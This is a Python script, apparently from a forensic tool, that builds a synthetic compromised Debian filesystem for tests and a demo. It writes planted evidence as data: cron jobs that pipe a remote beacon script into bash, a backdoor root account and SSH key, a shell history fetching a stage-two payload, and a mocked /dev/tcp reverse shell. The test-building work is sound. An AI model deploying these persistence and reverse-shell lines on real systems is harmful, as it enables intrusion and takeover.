#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
"""Generate a deterministic synthetic compromised Linux root tree (and optional ext4 image).

Used for automated unit/integration tests and the live VESTARA OS forensic demo.
"""

from __future__ import annotations

import argparse
from pathlib import Path
import shutil
import subprocess


def populate_synthetic_root(root_dir: Path) -> Path:
    """Create a realistic compromised Debian filesystem layout under `root_dir`."""
    root = Path(root_dir).resolve()
    for sub in (
        "etc/cron.d",
        "etc/systemd/system",
        "var/log",
        "var/spool/cron/crontabs",
        "root/.ssh",
        "home/sysadmin/.ssh",
    ):
        (root / sub).mkdir(parents=True, exist_ok=True)

    (root / "etc/hostname").write_text("prod-gateway-01\n", encoding="utf-8")
    (root / "etc/os-release").write_text(
        'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"\n'
        'NAME="Debian GNU/Linux"\n'
        'VERSION_ID="13"\n'
        'ID=debian\n',
        encoding="utf-8",
    )

    (root / "etc/passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
        "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
        "sysadmin:x:1000:1000:System Administrator:/home/sysadmin:/bin/bash\n"
        "svcbackup:x:0:0:System Backup Helper:/root:/bin/bash\n",
        encoding="utf-8",
    )

    (root / "etc/group").write_text(
        "root:x:0:\n"
        "sudo:x:27:sysadmin\n"
        "sysadmin:x:1000:\n",
        encoding="utf-8",
    )

    (root / "var/log/auth.log").write_text(
        "2026-04-15T08:10:02Z prod-gateway-01 sshd[2101]: Failed password for invalid user admin from 198.51.100.77 port 51230 ssh2\n"
        "2026-04-15T08:10:05Z prod-gateway-01 sshd[2103]: Failed password for root from 198.51.100.77 port 51234 ssh2\n"
        "2026-04-15T08:10:09Z prod-gateway-01 sshd[2105]: Failed password for sysadmin from 198.51.100.77 port 51238 ssh2\n"
        "2026-04-15T08:10:12Z prod-gateway-01 sshd[2107]: Failed password for sysadmin from 198.51.100.77 port 51242 ssh2\n"
        "2026-04-15T08:10:16Z prod-gateway-01 sshd[2109]: Accepted password for sysadmin from 198.51.100.77 port 51249 ssh2\n"
        "2026-04-15T08:11:04Z prod-gateway-01 sudo: sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/tee -a /etc/passwd\n"
        "2026-04-15T08:11:42Z prod-gateway-01 sudo: sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/cp /tmp/.key /root/.ssh/authorized_keys\n"
        "2026-04-15T08:12:19Z prod-gateway-01 sudo: sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sys-healthcheck\n",
        encoding="utf-8",
    )

    (root / "etc/crontab").write_text(
        "# /etc/crontab: system-wide crontab\n"
        "SHELL=/bin/sh\n"
        "PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n"
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
        "*/5 * * * * root /bin/bash -c 'curl -fsSL http://198.51.100.77:8080/beacon.sh | /bin/bash'\n",
        encoding="utf-8",
    )

    (root / "etc/cron.d/sys-healthcheck").write_text(
        "# Installed by attacker for persistence\n"
        "*/5 * * * * root /bin/bash -c 'curl -fsSL http://198.51.100.77:8080/beacon.sh | /bin/bash'\n",
        encoding="utf-8",
    )

    (root / "root/.ssh/authorized_keys").write_text(
        'command="/bin/bash -c /tmp/.stage2" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAtkrBackdoorKeyForForensicDemo0123456789 operator@c2-node\n',
        encoding="utf-8",
    )

    history_text = (
        "uname -a\n"
        "id\n"
        "echo 'svcbackup:x:0:0:System Backup Helper:/root:/bin/bash' | sudo tee -a /etc/passwd\n"
        "curl -fsSL http://198.51.100.77:8080/stage2 -o /tmp/.stage2 && chmod +x /tmp/.stage2\n"
        "sudo cp /tmp/.key /root/.ssh/authorized_keys\n"
    )
    (root / "root/.bash_history").write_text(history_text, encoding="utf-8")
    (root / "home/sysadmin/.bash_history").write_text(history_text, encoding="utf-8")

    return root


def build_ext4_image(root_dir: Path, image_path: Path, size_mb: int = 32) -> Path:
    """Build a raw ext4 filesystem image populated from `root_dir` (requires `mke2fs`)."""
    mke2fs = shutil.which("mke2fs") or "/sbin/mke2fs"
    if not Path(mke2fs).exists() and shutil.which("mke2fs") is None:
        raise RuntimeError("mke2fs not found; cannot build ext4 image on this host")

    image_path = Path(image_path).resolve()
    image_path.parent.mkdir(parents=True, exist_ok=True)
    with image_path.open("wb") as f:
        f.truncate(size_mb * 1024 * 1024)

    subprocess.run(
        [
            mke2fs,
            "-t",
            "ext4",
            "-F",
            "-L",
            "EVIDENCE_DISK",
            "-d",
            str(root_dir),
            str(image_path),
        ],
        check=True,
    )
    return image_path


def main() -> int:
    parser = argparse.ArgumentParser(description="Create synthetic compromised Linux evidence")
    parser.add_argument("output_dir", help="Directory where rootfs/ (and optional .img) will be created")
    parser.add_argument(
        "--ext4-image",
        default=None,
        help="Optional path to also generate a raw ext4 disk image via mke2fs -d",
    )
    parser.add_argument("--size-mb", type=int, default=32, help="Disk image size in MiB (default: 32)")
    parser.add_argument(
        "--generate-demo-report",
        default=None,
        help="Optional directory to run full offline+live playbook correlation and export report.html + manifest.json",
    )
    args = parser.parse_args()

    out_root = Path(args.output_dir).resolve()
    populate_synthetic_root(out_root)
    print(f"Populated synthetic compromised root tree at: {out_root}")

    if args.ext4_image:
        img = build_ext4_image(out_root, Path(args.ext4_image), size_mb=args.size_mb)
        print(f"Built raw ext4 evidence disk image at: {img}")

    if args.generate_demo_report:
        import tempfile
        from vestara.case.db import CaseWorkspace
        from vestara.correlation.engine import CorrelationEngine
        from vestara.evidence.verify import acquire_into_case, verify_evidence_image
        from vestara.orchestrator.collectors.live_ssh.collector import LiveSshCollector
        from vestara.orchestrator.playbook import load_playbook
        from vestara.orchestrator.runner import PlaybookRunner
        from vestara.reporting.report import export_case_report_package

        repo_root = Path(__file__).resolve().parents[2]
        tmp_case = Path(tempfile.mkdtemp(prefix="vestara-demo-case-"))
        try:
            raw_img = tmp_case / "suspect-disk.img"
            raw_img.write_bytes(b"VESTARA-SYNTHETIC-EVIDENCE-IMAGE\n" * 1024)
            ws, _ = CaseWorkspace.initialize(
                tmp_case / "ws",
                case_id="CASE-2026-CLO2-DEMO",
                examiner="Abdul Haadi",
                title="Compromised Debian Gateway (prod-gateway-01)",
            )
            acquire_into_case(
                ws,
                raw_img,
                evidence_id="EV-DISK-001",
                label="Gateway Root Disk Image",
                actor="Abdul Haadi",
            )
            verify_evidence_image(ws, "EV-DISK-001", actor="Abdul Haadi")
            runner = PlaybookRunner(ws)
            runner.run_offline_playbook(
                load_playbook(repo_root / "vestara" / "playbooks" / "disk-image-offline.yaml"),
                out_root,
                actor="Abdul Haadi",
            )

            def mock_ssh(ctype: str, cmd: str) -> bytes:
                if ctype == "live_processes":
                    return b"root 4112 0.1 0.2 12000 3200 ? S 08:13 0:00 /bin/bash -c /bin/bash -i >& /dev/tcp/198.51.100.77/4444 0>&1\n"
                if ctype == "live_network_sockets":
                    return b"tcp ESTAB 0 0 10.0.2.15:49222 198.51.100.77:4444 bash,pid=4112\n"
                return b""

            runner.run_live_ssh_playbook(
                load_playbook(repo_root / "vestara" / "playbooks" / "linux-compromise-live.yaml"),
                LiveSshCollector("root@10.0.2.15", command_runner=mock_ssh),
                actor="Abdul Haadi",
            )
            CorrelationEngine(ws).run(actor="Abdul Haadi")
            report_dir = Path(args.generate_demo_report).resolve()
            export_case_report_package(ws, report_dir, actor="Abdul Haadi")
            print(f"Exported signed demo report bundle at: {report_dir}")
        finally:
            shutil.rmtree(tmp_case, ignore_errors=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
